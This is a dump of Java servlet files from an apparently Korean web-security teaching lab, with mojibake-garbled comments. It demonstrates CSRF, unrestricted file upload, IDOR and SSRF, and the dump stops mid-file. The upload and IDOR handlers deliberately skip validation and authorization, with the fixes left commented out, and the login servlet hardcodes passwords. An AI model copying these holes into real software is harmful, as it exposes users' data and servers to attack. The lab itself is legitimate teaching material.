                out.println(".reset-btn {");
                out.println("    border: 1px solid #cfd8dc;");
                out.println("    background: #f8fafc;");
                out.println("    color: #555;");
                out.println("    padding: 8px 12px;");
                out.println("    border-radius: 7px;");
                out.println("    font-size: 13px;");
                out.println("    font-weight: bold;");
                out.println("    cursor: pointer;");
                out.println("}");
                out.println(".reset-btn:hover {");
                out.println("    background: #eef2f5;");
                out.println("}");
                out.println(".nav {");
                out.println("    margin-top: 30px;");
                out.println("    padding-top: 22px;");
                out.println("    border-top: 1px solid #e5e8eb;");
                out.println("    display: flex;");
                out.println("    justify-content: space-between;");
                out.println("    align-items: center;");
                out.println("    gap: 12px;");
                out.println("}");
                out.println(".nav form {");
                out.println("    margin: 0;");
                out.println("}");
                out.println(".reset-btn {");
                out.println("    border: 1px solid #cfd8dc;");
                out.println("    background: #f8fafc;");
                out.println("    color: #555;");
                out.println("    padding: 10px 16px;");
                out.println("    border-radius: 8px;");
                out.println("    font-weight: bold;");
                out.println("    cursor: pointer;");
                out.println("}");
                out.println(".reset-btn:hover {");
                out.println("    background: #eef2f5;");
                out.println("}");
                out.println("@media (max-width: 700px) {");
                out.println("    .form-row { flex-direction: column; }");
                out.println("}");
                out.println("</style>");
                out.println("</head>");
                out.println("<body>");

                out.println("<div class='top-bar'>CSRF ?ㅼ뒿 - ?대찓??蹂寃?/div>");

                out.println("<div class='container'>");
                out.println("<div class='card'>");

                out.println("<div>");
                out.println("<span class='badge'>?꾩옱 濡쒓렇???ъ슜?? " + userId + "</span>");
                out.println("</div>");

                out.println("<h2 class='section-title'>?꾩옱 ?대찓??/h2>");
                out.println("<div class='info-box'>");
                out.println("<div>?꾩옱 怨꾩젙???깅줉???대찓??二쇱냼?낅땲??</div>");
                out.println("<div class='email-value'>" + email + "</div>");
                out.println("</div>");

                out.println("<h2 class='section-title'>?뺤긽 ?대찓??蹂寃?/h2>");
                out.println("<form action='" + request.getContextPath() + "/csrf/change-email' method='post'>");

                /*
                 * [?쒗걧?댁퐫???곸슜 ?꾩튂]
                 *
                 * 諛⑹뼱 ?곸슜 ???꾨옒 hidden input??異붽??쒕떎.
                 *
                 * out.println(
                 * \"<input type='hidden' name='csrfToken' value='\" + csrfToken + \"'>\");
                 */

                out.println("<div class='form-row'>");
                out.println("<input type='email' name='newEmail' value='alice-normal@test.com'>");
                out.println("<button type='submit'>?대찓??蹂寃?/button>");
                out.println("</div>");
                out.println("</form>");

                out.println("<h2 class='section-title'>怨듦꺽 ?ㅼ뒿</h2>");
                out.println("<div class='attack-box'>");
                out.println("<p>alice濡?濡쒓렇?명븳 ?곹깭?먯꽌 怨듦꺽???섏씠吏???묒냽?섎㈃, ?ъ슜?먭? 吏곸젒 ?낅젰?섏? ?딆븘???대찓??蹂寃??붿껌???먮룞 ?꾩넚?⑸땲??</p>");
                out.println("<a class='btn btn-danger' href='http://localhost:9090/csrf_attack.html'>怨듦꺽???섏씠吏 ?닿린</a>");
                out.println("</div>");

                out.println("<div class='nav'>");
                out.println("<a class='btn btn-secondary' href='" + request.getContextPath() + "/home.jsp'>?덉쑝濡?/a>");
                out.println("<form action='" + request.getContextPath() + "/csrf/reset-email' method='post'>");
                out.println("<button class='reset-btn' type='submit'>?대찓??珥덇린??/button>");
                out.println("</form>");
                out.println("</div>");

                out.println("</div>");
                out.println("</div>");

                out.println("</body>");
                out.println("</html>");
        }
}
```

## D:\security-lab-work\security-lab\src\main\java\com\example\securitylab\FileUploadServlet.java
```java
package com.example.securitylab;

import java.io.File;
import java.io.IOException;
import java.io.InputStream;
import java.io.PrintWriter;
import java.nio.file.Paths;
import java.util.UUID;

import javax.servlet.ServletException;
import javax.servlet.annotation.MultipartConfig;
import javax.servlet.annotation.WebServlet;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import javax.servlet.http.HttpSession;
import javax.servlet.http.Part;

@WebServlet("/profile/upload")
@MultipartConfig(maxFileSize = 1024 * 1024)
public class FileUploadServlet extends HttpServlet {

    @Override
    protected void doPost(HttpServletRequest request, HttpServletResponse response)
            throws ServletException, IOException {

        request.setCharacterEncoding("UTF-8");
        response.setContentType("text/html; charset=UTF-8");

        HttpSession session = request.getSession(false);

        if (session == null || session.getAttribute("userId") == null) {
            response.sendRedirect(request.getContextPath() + "/login.jsp");
            return;
        }

        String userId = (String) session.getAttribute("userId");

        Part filePart = request.getPart("file");

        if (filePart == null || filePart.getSize() == 0) {
            response.sendRedirect(request.getContextPath() + "/upload/lab");
            return;
        }

        String submittedFileName = Paths.get(filePart.getSubmittedFileName()).getFileName().toString();

        /*
         * [?쒗걧?댁퐫???곸슜 ?꾩튂]
         *
         * ?꾨옒 寃利?肄붾뱶瑜?異붽??섎㈃ ?대?吏媛 ?꾨땶 ?뚯씪 ?낅줈?쒕? 李⑤떒?????덈떎.
         *
         * String extension = getExtension(submittedFileName);
         *
         * if (!isAllowedExtension(extension) || !hasValidImageSignature(filePart,
         * extension)) {
         * showForbiddenPage(request, response, submittedFileName);
         * return;
         * }
         */

        /*
         * [痍⑥빟 肄붾뱶 ?꾩튂]
         *
         * 臾몄젣??
         * 1. ?뺤옣??allowlist 寃利??놁쓬
         * 2. MIME ???寃利??놁쓬
         * 3. ?뚯씪 ?쒓렇?덉쿂 寃利??놁쓬
         * 4. ?ъ슜?먭? ?щ┛ ?뚯씪紐낆쓣 洹몃?濡??ъ슜
         * 5. ?뱀뿉??吏곸젒 ?묎렐 媛?ν븳 /uploads 寃쎈줈?????
         */
        String uploadPath = getServletContext().getRealPath("/uploads");

        File uploadDir = new File(uploadPath);

        if (!uploadDir.exists()) {
            uploadDir.mkdirs();
        }

        File savedFile = new File(uploadDir, submittedFileName);
        filePart.write(savedFile.getAbsolutePath());

        String fileUrl = request.getContextPath() + "/uploads/" + submittedFileName;
        session.setAttribute("profileImageUrl", fileUrl);

        boolean imageExtension = isImageExtension(submittedFileName);

        PrintWriter out = response.getWriter();

        out.println("<!DOCTYPE html>");
        out.println("<html lang='ko'>");
        out.println("<head>");
        out.println("<meta charset='UTF-8'>");
        out.println("<title>?꾨줈???대?吏 ?낅줈??寃곌낵</title>");

        out.println("<style>");
        out.println(
                "body { margin: 0; font-family: Arial, 'Malgun Gothic', sans-serif; background: #f4f6f8; color: #222; }");
        out.println(
                ".top-bar { background: #0b78b6; color: white; padding: 22px 40px; font-size: 26px; font-weight: bold; }");
        out.println(".container { max-width: 850px; margin: 40px auto; padding: 0 20px; }");
        out.println(
                ".card { background: white; border-radius: 14px; box-shadow: 0 4px 14px rgba(0,0,0,0.08); padding: 34px; }");
        out.println(
                ".badge { display: inline-block; background: #eef6fb; color: #0b5f8f; padding: 8px 14px; border-radius: 20px; font-weight: bold; margin-bottom: 24px; }");
        out.println(
                ".section-title { font-size: 24px; margin: 24px 0 16px 0; border-left: 6px solid #0b78b6; padding-left: 12px; }");
        out.println(".info-table { width: 100%; border-collapse: collapse; margin-top: 12px; }");
        out.println(
                ".info-table th { width: 190px; text-align: left; background: #f0f3f5; padding: 14px; border-bottom: 1px solid #ddd; }");
        out.println(".info-table td { padding: 14px; border-bottom: 1px solid #ddd; word-break: break-all; }");
        out.println(
                ".preview-area { margin-top: 22px; padding: 22px; border-radius: 12px; background: #f8fafc; border: 1px solid #e1e7ec; }");
        out.println(
                ".preview-img { max-width: 260px; max-height: 260px; border-radius: 12px; border: 1px solid #d9e2ec; background: white; }");
        out.println(
                ".attack-alert { margin-top: 24px; padding: 18px 20px; border-radius: 10px; background: #fff1f0; border: 1px solid #ffccc7; color: #cf1322; font-size: 18px; font-weight: bold; }");
        out.println(
                ".normal-alert { margin-top: 24px; padding: 18px 20px; border-radius: 10px; background: #f6ffed; border: 1px solid #b7eb8f; color: #237804; font-size: 18px; font-weight: bold; }");
        out.println(".nav { margin-top: 28px; padding-top: 22px; border-top: 1px solid #e5e8eb; }");
        out.println(
                ".nav a { display: inline-block; padding: 10px 16px; border-radius: 8px; background: #0b78b6; color: white; text-decoration: none; font-weight: bold; margin-right: 8px; }");
        out.println(".nav a.secondary { background: #6c757d; }");
        out.println("</style>");

        out.println("</head>");
        out.println("<body>");

        out.println("<div class='top-bar'>Profile Settings</div>");

        out.println("<div class='container'>");
        out.println("<div class='card'>");

        out.println("<div class='badge'>?꾩옱 濡쒓렇???ъ슜?? " + userId + "</div>");

        out.println("<h1>?낅줈???꾨즺</h1>");

        out.println("<h2 class='section-title'>?낅줈???뚯씪 ?뺣낫</h2>");
        out.println("<table class='info-table'>");
        out.println("<tr><th>?뚯씪紐?/th><td>" + submittedFileName + "</td></tr>");
        out.println("<tr><th>???寃쎈줈</th><td>/uploads/" + submittedFileName + "</td></tr>");
        out.println(
                "<tr><th>吏곸젒 ?묎렐 URL</th><td><a href='" + fileUrl + "' target='_blank'>" + fileUrl + "</a></td></tr>");
        out.println("</table>");

        out.println("<div class='preview-area'>");

        if (imageExtension) {
            out.println("<h2 class='section-title'>?꾨줈???대?吏 誘몃━蹂닿린</h2>");
            out.println("<img class='preview-img' src='" + fileUrl + "' alt='uploaded profile image'>");
        } else {
            out.println("<h2 class='section-title'>?낅줈?쒕맂 ?뚯씪 ?뺤씤</h2>");
            out.println("<p>???뚯씪? ?대?吏 ?뺤옣?먭? ?꾨땲吏留??낅줈?쒓? ?덉슜?섏뿀?듬땲??</p>");
            out.println("<p><a href='" + fileUrl + "' target='_blank'>?낅줈?쒕맂 ?뚯씪 吏곸젒 ?닿린</a></p>");
        }

        out.println("</div>");

        if (imageExtension) {
            out.println("<div class='normal-alert'>?뺤긽 ?낅줈?? ?대?吏 ?뚯씪???낅줈?쒕릺?덉뒿?덈떎.</div>");
        } else {
            out.println("<div class='attack-alert'>怨듦꺽 ?깃났: ?대?吏媛 ?꾨땶 ?뚯씪???낅줈?쒕릺怨??뱀뿉??吏곸젒 ?묎렐 媛?ν빀?덈떎.</div>");
        }

        out.println("<div class='nav'>");
        out.println("<a href='" + request.getContextPath() + "/upload/lab'>?꾨줈???대?吏 蹂寃쎌쑝濡?/a>");
        out.println("<a class='secondary' href='" + request.getContextPath() + "/home.jsp'>?덉쑝濡?/a>");
        out.println("</div>");

        out.println("</div>");
        out.println("</div>");

        out.println("</body>");
        out.println("</html>");
    }

    private boolean isImageExtension(String fileName) {
        String lower = fileName.toLowerCase();

        return lower.endsWith(".jpg")
                || lower.endsWith(".jpeg")
                || lower.endsWith(".png")
                || lower.endsWith(".gif");
    }

    private String getExtension(String fileName) {
        int dotIndex = fileName.lastIndexOf(".");

        if (dotIndex == -1) {
            return "";
        }

        return fileName.substring(dotIndex + 1).toLowerCase();
    }

    private boolean isAllowedExtension(String extension) {
        return "jpg".equals(extension)
                || "jpeg".equals(extension)
                || "png".equals(extension)
                || "gif".equals(extension);
    }

    private boolean hasValidImageSignature(Part filePart, String extension) throws IOException {
        byte[] header = new byte[8];

        try (InputStream inputStream = filePart.getInputStream()) {
            int readBytes = inputStream.read(header);

            if (readBytes < 4) {
                return false;
            }
        }

        if ("jpg".equals(extension) || "jpeg".equals(extension)) {
            return (header[0] & 0xFF) == 0xFF
                    && (header[1] & 0xFF) == 0xD8
                    && (header[2] & 0xFF) == 0xFF;
        }

        if ("png".equals(extension)) {
            return (header[0] & 0xFF) == 0x89
                    && header[1] == 0x50
                    && header[2] == 0x4E
                    && header[3] == 0x47;
        }

        if ("gif".equals(extension)) {
            return header[0] == 0x47
                    && header[1] == 0x49
                    && header[2] == 0x46;
        }

        return false;
    }

    private void showForbiddenPage(HttpServletRequest request, HttpServletResponse response, String fileName)
            throws IOException {

        response.setStatus(HttpServletResponse.SC_FORBIDDEN);

        PrintWriter out = response.getWriter();

        out.println("<!DOCTYPE html>");
        out.println("<html lang='ko'>");
        out.println("<head>");
        out.println("<meta charset='UTF-8'>");
        out.println("<title>?뚯씪 ?낅줈??李⑤떒</title>");
        out.println("<style>");
        out.println(
                "body { margin: 0; font-family: Arial, 'Malgun Gothic', sans-serif; background: #f4f6f8; color: #222; }");
        out.println(
                ".top-bar { background: #cf1322; color: white; padding: 22px 40px; font-size: 26px; font-weight: bold; }");
        out.println(".container { max-width: 850px; margin: 40px auto; padding: 0 20px; }");
        out.println(
                ".card { background: white; border-radius: 14px; box-shadow: 0 4px 14px rgba(0,0,0,0.08); padding: 34px; }");
        out.println(
                ".forbidden { padding: 20px; border-radius: 10px; background: #fff1f0; border: 1px solid #ffccc7; color: #cf1322; font-size: 18px; font-weight: bold; }");
        out.println(".nav { margin-top: 28px; }");
        out.println(
                ".nav a { display: inline-block; padding: 10px 16px; border-radius: 8px; background: #0b78b6; color: white; text-decoration: none; font-weight: bold; }");
        out.println("</style>");
        out.println("</head>");
        out.println("<body>");
        out.println("<div class='top-bar'>403 Forbidden</div>");
        out.println("<div class='container'>");
        out.println("<div class='card'>");
        out.println("<div class='forbidden'>?덉슜?섏? ?딅뒗 ?뚯씪 ?뺤떇?낅땲??</div>");
        out.println("<p><strong>諛⑹뼱 ?깃났:</strong> ?대?吏 ?뚯씪???꾨땶 ?낅줈???붿껌??李⑤떒?덉뒿?덈떎.</p>");
        out.println("<p>?낅줈???쒕룄 ?뚯씪紐? " + fileName + "</p>");
        out.println("<div class='nav'>");
        out.println("<a href='" + request.getContextPath() + "/upload/lab'>?꾨줈???대?吏 蹂寃쎌쑝濡?/a>");
        out.println("</div>");
        out.println("</div>");
        out.println("</div>");
        out.println("</body>");
        out.println("</html>");
    }
}
```

## D:\security-lab-work\security-lab\src\main\java\com\example\securitylab\IdorOrderDetailServlet.java
```java
package com.example.securitylab;

import java.io.IOException;
import java.io.PrintWriter;

import javax.servlet.ServletException;
import javax.servlet.annotation.WebServlet;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import javax.servlet.http.HttpSession;

@WebServlet("/idor/detail")
public class IdorOrderDetailServlet extends HttpServlet {

    @Override
    protected void doGet(HttpServletRequest request, HttpServletResponse response)
            throws ServletException, IOException {

        request.setCharacterEncoding("UTF-8");
        response.setContentType("text/html; charset=UTF-8");

        HttpSession session = request.getSession(false);

        if (session == null || session.getAttribute("userId") == null) {
            response.sendRedirect(request.getContextPath() + "/login.jsp");
            return;
        }

        String loginUserId = (String) session.getAttribute("userId");
        String orderIdParam = request.getParameter("orderId");

        if (orderIdParam == null || orderIdParam.isEmpty()) {
            response.sendError(HttpServletResponse.SC_BAD_REQUEST, "orderId ?뚮씪誘명꽣媛 ?꾩슂?⑸땲??");
            return;
        }

        int orderId = Integer.parseInt(orderIdParam);

        /*
         * [痍⑥빟 肄붾뱶 ?꾩튂]
         *
         * 臾몄젣??
         * orderId留뚯쑝濡?二쇰Ц ?뺣낫瑜?議고쉶?쒕떎.
         * ?꾩옱 濡쒓렇?명븳 ?ъ슜??loginUserId)? 二쇰Ц ?뚯쑀??ownerId)媛 媛숈?吏 ?뺤씤?섏? ?딅뒗??
         */
        Order order = OrderRepository.findByOrderId(orderId);

        PrintWriter out = response.getWriter();

        /*
         * [?쒗걧?댁퐫???곸슜 ?꾩튂]
         *
         * ?꾨옒 ?멸? 寃利?肄붾뱶瑜?異붽??섎㈃ IDOR 怨듦꺽??李⑤떒?????덈떎.
         *
         * if (order != null && !loginUserId.equals(order.getOwnerId())) {
         * showForbiddenPage(request, response, out);
         * return;
         * }
         */

        out.println("<!DOCTYPE html>");
        out.println("<html lang='ko'>");
        out.println("<head>");
        out.println("<meta charset='UTF-8'>");
        out.println("<title>IDOR ?ㅼ뒿 - 二쇰Ц ?곸꽭</title>");
        out.println("<style>");
        out.println("body {");
        out.println("    margin: 0;");
        out.println("    font-family: Arial, 'Malgun Gothic', sans-serif;");
        out.println("    background: #f4f6f8;");
        out.println("    color: #222;");
        out.println("}");
        out.println(".top-bar {");
        out.println("    background: #0b78b6;");
        out.println("    color: white;");
        out.println("    padding: 22px 40px;");
        out.println("    font-size: 26px;");
        out.println("    font-weight: bold;");
        out.println("}");
        out.println(".container {");
        out.println("    max-width: 900px;");
        out.println("    margin: 40px auto;");
        out.println("    padding: 0 20px;");
        out.println("}");
        out.println(".card {");
        out.println("    background: white;");
        out.println("    border-radius: 12px;");
        out.println("    box-shadow: 0 4px 14px rgba(0,0,0,0.08);");
        out.println("    padding: 32px;");
        out.println("}");
        out.println(".meta {");
        out.println("    display: inline-block;");
        out.println("    background: #eef6fb;");
        out.println("    color: #0b5f8f;");
        out.println("    padding: 8px 14px;");
        out.println("    border-radius: 20px;");
        out.println("    font-weight: bold;");
        out.println("    margin-bottom: 24px;");
        out.println("}");
        out.println(".section-title {");
        out.println("    font-size: 24px;");
        out.println("    margin: 8px 0 20px 0;");
        out.println("    border-left: 6px solid #0b78b6;");
        out.println("    padding-left: 12px;");
        out.println("}");
        out.println(".info-table {");
        out.println("    width: 100%;");
        out.println("    border-collapse: collapse;");
        out.println("    margin-top: 12px;");
        out.println("}");
        out.println(".info-table th {");
        out.println("    width: 180px;");
        out.println("    text-align: left;");
        out.println("    background: #f0f3f5;");
        out.println("    padding: 14px;");
        out.println("    border-bottom: 1px solid #ddd;");
        out.println("}");
        out.println(".info-table td {");
        out.println("    padding: 14px;");
        out.println("    border-bottom: 1px solid #ddd;");
        out.println("}");
        out.println(".attack-alert {");
        out.println("    margin-top: 28px;");
        out.println("    padding: 18px 20px;");
        out.println("    border-radius: 10px;");
        out.println("    background: #fff1f0;");
        out.println("    border: 1px solid #ffccc7;");
        out.println("    color: #cf1322;");
        out.println("    font-size: 18px;");
        out.println("    font-weight: bold;");
        out.println("}");
        out.println(".normal-alert {");
        out.println("    margin-top: 28px;");
        out.println("    padding: 18px 20px;");
        out.println("    border-radius: 10px;");
        out.println("    background: #f6ffed;");
        out.println("    border: 1px solid #b7eb8f;");
        out.println("    color: #237804;");
        out.println("    font-size: 18px;");
        out.println("    font-weight: bold;");
        out.println("}");
        out.println(".nav {");
        out.println("    margin-top: 28px;");
        out.println("}");
        out.println(".nav a {");
        out.println("    display: inline-block;");
        out.println("    margin-right: 10px;");
        out.println("    padding: 10px 16px;");
        out.println("    border-radius: 8px;");
        out.println("    background: #0b78b6;");
        out.println("    color: white;");
        out.println("    text-decoration: none;");
        out.println("    font-weight: bold;");
        out.println("}");
        out.println(".nav a.secondary {");
        out.println("    background: #6c757d;");
        out.println("}");
        out.println("</style>");
        out.println("</head>");
        out.println("<body>");

        out.println("<div class='top-bar'>IDOR ?ㅼ뒿 - 二쇰Ц ?곸꽭</div>");

        out.println("<div class='container'>");
        out.println("<div class='card'>");

        out.println("<div class='meta'>?꾩옱 濡쒓렇???ъ슜?? " + loginUserId + "</div>");

        if (order == null) {
            out.println("<h2 class='section-title'>議고쉶 寃곌낵</h2>");
            out.println("<p>?대떦 二쇰Ц??議댁옱?섏? ?딆뒿?덈떎.</p>");
        } else {
            out.println("<h2 class='section-title'>二쇰Ц ?뺣낫</h2>");

            out.println("<table class='info-table'>");
            out.println("<tr>");
            out.println("<th>二쇰Ц ID</th>");
            out.println("<td>" + order.getOrderId() + "</td>");
            out.println("</tr>");

            out.println("<tr>");
            out.println("<th>二쇰Ц ?뚯쑀??/th>");
            out.println("<td>" + order.getOwnerId() + "</td>");
            out.println("</tr>");

            out.println("<tr>");
            out.println("<th>?곹뭹紐?/th>");
            out.println("<td>" + order.getProductName() + "</td>");
            out.println("</tr>");

            out.println("<tr>");
            out.println("<th>媛寃?/th>");
            out.println("<td>" + order.getPrice() + "??/td>");
            out.println("</tr>");
            out.println("</table>");

            if (!loginUserId.equals(order.getOwnerId())) {
                out.println("<div class='attack-alert'>");
                out.println("怨듦꺽 ?깃났: ?ㅻⅨ ?ъ슜?먯쓽 二쇰Ц ?뺣낫媛 ?몄텧?섏뿀?듬땲??");
                out.println("</div>");
            } else {
                out.println("<div class='normal-alert'>");
                out.println("?뺤긽 議고쉶: 蹂몄씤??二쇰Ц ?뺣낫?낅땲??");
                out.println("</div>");
            }
        }

        out.println("<div class='nav'>");
        out.println("<a href='" + request.getContextPath() + "/home.jsp'>?덉쑝濡?/a>");
        out.println("</div>");

        out.println("</div>");
        out.println("</div>");

        out.println("</body>");
        out.println("</html>");
    }

    private void showForbiddenPage(HttpServletRequest request, HttpServletResponse response, PrintWriter out) {
        response.setStatus(HttpServletResponse.SC_FORBIDDEN);

        out.println("<!DOCTYPE html>");
        out.println("<html lang='ko'>");
        out.println("<head>");
        out.println("<meta charset='UTF-8'>");
        out.println("<title>IDOR 諛⑹뼱 ?깃났</title>");
        out.println("<style>");
        out.println(
                "body { margin: 0; font-family: Arial, 'Malgun Gothic', sans-serif; background: #f4f6f8; color: #222; }");
        out.println(
                ".top-bar { background: #cf1322; color: white; padding: 22px 40px; font-size: 26px; font-weight: bold; }");
        out.println(".container { max-width: 900px; margin: 40px auto; padding: 0 20px; }");
        out.println(
                ".card { background: white; border-radius: 12px; box-shadow: 0 4px 14px rgba(0,0,0,0.08); padding: 32px; }");
        out.println(
                ".forbidden { padding: 20px; border-radius: 10px; background: #fff1f0; border: 1px solid #ffccc7; color: #cf1322; font-size: 18px; font-weight: bold; }");
        out.println(".nav { margin-top: 28px; }");
        out.println(
                ".nav a { display: inline-block; padding: 10px 16px; border-radius: 8px; background: #0b78b6; color: white; text-decoration: none; font-weight: bold; }");
        out.println("</style>");
        out.println("</head>");
        out.println("<body>");
        out.println("<div class='top-bar'>403 Forbidden</div>");
        out.println("<div class='container'>");
        out.println("<div class='card'>");
        out.println("<div class='forbidden'>沅뚰븳 ?놁쓬: ?ㅻⅨ ?ъ슜?먯쓽 二쇰Ц ?뺣낫?먮뒗 ?묎렐?????놁뒿?덈떎.</div>");
        out.println("<p><strong>諛⑹뼱 ?깃났:</strong> 濡쒓렇???ъ슜?먯? 二쇰Ц ?뚯쑀?먭? ?쇱튂?섏? ?딆븘 ?붿껌??李⑤떒?덉뒿?덈떎.</p>");
        out.println("<div class='nav'>");
        out.println("<a href='" + request.getContextPath() + "/home.jsp'>?덉쑝濡?/a>");
        out.println("</div>");
        out.println("</div>");
        out.println("</div>");
        out.println("</body>");
        out.println("</html>");
    }
}
```

## D:\security-lab-work\security-lab\src\main\java\com\example\securitylab\LoginServlet.java
```java
package com.example.securitylab;

import java.io.IOException;
import java.util.HashMap;
import java.util.Map;

import javax.servlet.ServletException;
import javax.servlet.annotation.WebServlet;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import javax.servlet.http.HttpSession;

@WebServlet("/login")
public class LoginServlet extends HttpServlet {

    private static final Map<String, String> USERS = new HashMap<>();

    static {
        USERS.put("alice", "alice1234");
        USERS.put("bob", "bob1234");
    }

    @Override
    protected void doPost(HttpServletRequest request, HttpServletResponse response)
            throws ServletException, IOException {

        request.setCharacterEncoding("UTF-8");

        String userId = request.getParameter("userId");
        String password = request.getParameter("password");

        if (USERS.containsKey(userId) && USERS.get(userId).equals(password)) {
            HttpSession session = request.getSession();
            session.setAttribute("userId", userId);

            response.sendRedirect(request.getContextPath() + "/home.jsp");
        } else {
            response.sendRedirect(request.getContextPath() + "/login.jsp?error=1");
        }
    }
}
```

## D:\security-lab-work\security-lab\src\main\java\com\example\securitylab\LogoutServlet.java
```java
package com.example.securitylab;

import java.io.IOException;

import javax.servlet.ServletException;
import javax.servlet.annotation.WebServlet;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import javax.servlet.http.HttpSession;

@WebServlet("/logout")
public class LogoutServlet extends HttpServlet {

    @Override
    protected void doGet(HttpServletRequest request, HttpServletResponse response)
            throws ServletException, IOException {

        HttpSession session = request.getSession(false);

        if (session != null) {
            session.invalidate();
        }

        response.sendRedirect(request.getContextPath() + "/index.jsp");
    }
}
```

## D:\security-lab-work\security-lab\src\main\java\com\example\securitylab\Order.java
```java
package com.example.securitylab;

public class Order {
    private int orderId;
    private String ownerId;
    private String productName;
    private int price;

    public Order(int orderId, String ownerId, String productName, int price) {
        this.orderId = orderId;
        this.ownerId = ownerId;
        this.productName = productName;
        this.price = price;
    }

    public int getOrderId() {
        return orderId;
    }

    public String getOwnerId() {
        return ownerId;
    }

    public String getProductName() {
        return productName;
    }

    public int getPrice() {
        return price;
    }
}
```

## D:\security-lab-work\security-lab\src\main\java\com\example\securitylab\OrderRepository.java
```java
package com.example.securitylab;

import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Map;

public class OrderRepository {

    private static final Map<Integer, Order> ORDERS = new HashMap<>();

    static {
        ORDERS.put(1001, new Order(1001, "alice", "?명듃遺?, 1500000));
        ORDERS.put(1002, new Order(1002, "bob", "?ㅻ쭏?명룿", 900000));
    }

    public static Order findByOrderId(int orderId) {
        return ORDERS.get(orderId);
    }

    public static List<Order> findByOwnerId(String ownerId) {
        List<Order> result = new ArrayList<>();

        for (Order order : ORDERS.values()) {
            if (order.getOwnerId().equals(ownerId)) {
                result.add(order);
            }
        }

        return result;
    }
}
```

## D:\security-lab-work\security-lab\src\main\java\com\example\securitylab\PublicNewsServlet.java
```java
package com.example.securitylab;

import java.io.IOException;
import java.io.PrintWriter;

import javax.servlet.ServletException;
import javax.servlet.annotation.WebServlet;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;

@WebServlet("/ssrf/public-news")
public class PublicNewsServlet extends HttpServlet {

    @Override
    protected void doGet(HttpServletRequest request, HttpServletResponse response)
            throws ServletException, IOException {

        response.setContentType("text/html; charset=UTF-8");

        PrintWriter out = response.getWriter();

        out.println("<!DOCTYPE html>");
        out.println("<html lang='ko'>");
        out.println("<head>");
        out.println("<meta charset='UTF-8'>");

        // 誘몃━蹂닿린 移대뱶?먯꽌 ?쏀엳???쒕ぉ
        out.println("<title>?ㅽ뵂AI 蹂댁븞 ?곌뎄, 湲곗뾽???앹꽦??AI ?쒕퉬???덉젙??媛뺥솕??二쇰ぉ</title>");

        // 誘몃━蹂닿린 移대뱶?먯꽌 ?쏀엳???ㅻ챸
        out.println(
                "<meta name='description' content='援?궡??湲곗뾽?ㅼ씠 ?앹꽦??AI ?쒕퉬???뺤궛???곕씪 蹂댁븞 ?꾪삊 ??묎낵 ?덉쟾???쒕퉬???댁쁺 泥닿퀎 援ъ텞???띾룄瑜??닿퀬 ?덈떎.'>");

        out.println("<style>");
        out.println("body {");
        out.println("    margin: 0;");
        out.println("    font-family: Arial, 'Malgun Gothic', sans-serif;");
        out.println("    background: #f5f6f7;");
        out.println("    color: #222;");
        out.println("}");
        out.println(".top-header {");
        out.println("    background: white;");
        out.println("    border-bottom: 1px solid #e5e8eb;");
        out.println("}");
        out.println(".top-header-inner {");
        out.println("    max-width: 1000px;");
        out.println("    margin: 0 auto;");
        out.println("    padding: 18px 20px;");
        out.println("    display: flex;");
        out.println("    align-items: center;");
        out.println("    justify-content: space-between;");
        out.println("}");
        out.println(".logo {");
        out.println("    font-size: 28px;");
        out.println("    font-weight: 800;");
        out.println("    color: #0b78b6;");
        out.println("    letter-spacing: -0.5px;");
        out.println("}");
        out.println(".menu {");
        out.println("    color: #666;");
        out.println("    font-size: 14px;");
        out.println("}");
        out.println(".menu span {");
        out.println("    margin-left: 18px;");
        out.println("}");
        out.println(".container {");
        out.println("    max-width: 860px;");
        out.println("    margin: 32px auto;");
        out.println("    padding: 0 20px 40px 20px;");
        out.println("}");
        out.println(".article-card {");
        out.println("    background: white;");
        out.println("    border-radius: 12px;");
        out.println("    box-shadow: 0 3px 12px rgba(0,0,0,0.06);");
        out.println("    padding: 34px 36px;");
        out.println("}");
        out.println(".category {");
        out.println("    display: inline-block;");
        out.println("    color: #0b78b6;");
        out.println("    font-weight: bold;");
        out.println("    font-size: 14px;");
        out.println("    margin-bottom: 14px;");
        out.println("}");
        out.println(".title {");
        out.println("    margin: 0;");
        out.println("    font-size: 34px;");
        out.println("    line-height: 1.35;");
        out.println("    letter-spacing: -0.4px;");
        out.println("}");
        out.println(".summary {");
        out.println("    margin-top: 18px;");
        out.println("    font-size: 18px;");
        out.println("    line-height: 1.7;");
        out.println("    color: #444;");
        out.println("    padding-bottom: 20px;");
        out.println("    border-bottom: 1px solid #eceff2;");
        out.println("}");
        out.println(".meta {");
        out.println("    margin-top: 18px;");
        out.println("    color: #666;");
        out.println("    font-size: 14px;");
        out.println("    line-height: 1.7;");
        out.println("}");
        out.println(".reporter {");
        out.println("    font-weight: bold;");
        out.println("    color: #222;");
        out.println("}");
        out.println(".hero-image {");
        out.println("    margin: 28px 0 14px 0;");
        out.println("    height: 360px;");
        out.println("    border-radius: 12px;");
        out.println("    background: linear-gradient(135deg, #dbeafe 0%, #eef6fb 45%, #d9f0ff 100%);");
        out.println("    border: 1px solid #d7e5ef;");
        out.println("    display: flex;");
        out.println("    align-items: center;");
        out.println("    justify-content: center;");
        out.println("    flex-direction: column;");
        out.println("    text-align: center;");
        out.println("    color: #0b5f8f;");
        out.println("}");
        out.println(".hero-image .hero-main {");
        out.println("    font-size: 44px;");
        out.println("    font-weight: 800;");
        out.println("    margin-bottom: 10px;");
        out.println("}");
        out.println(".hero-image .hero-sub {");
        out.println("    font-size: 18px;");
        out.println("    color: #356b8d;");
        out.println("}");
        out.println(".caption {");
        out.println("    font-size: 13px;");
        out.println("    color: #777;");
        out.println("    margin-bottom: 26px;");
        out.println("}");
        out.println(".article-body {");
        out.println("    font-size: 17px;");
        out.println("    line-height: 1.95;");
        out.println("    color: #222;");
        out.println("}");
        out.println(".article-body p {");
        out.println("    margin: 0 0 22px 0;");
        out.println("}");
        out.println(".highlight-box {");
        out.println("    margin: 26px 0;");
        out.println("    padding: 20px 22px;");
        out.println("    background: #f8fafc;");
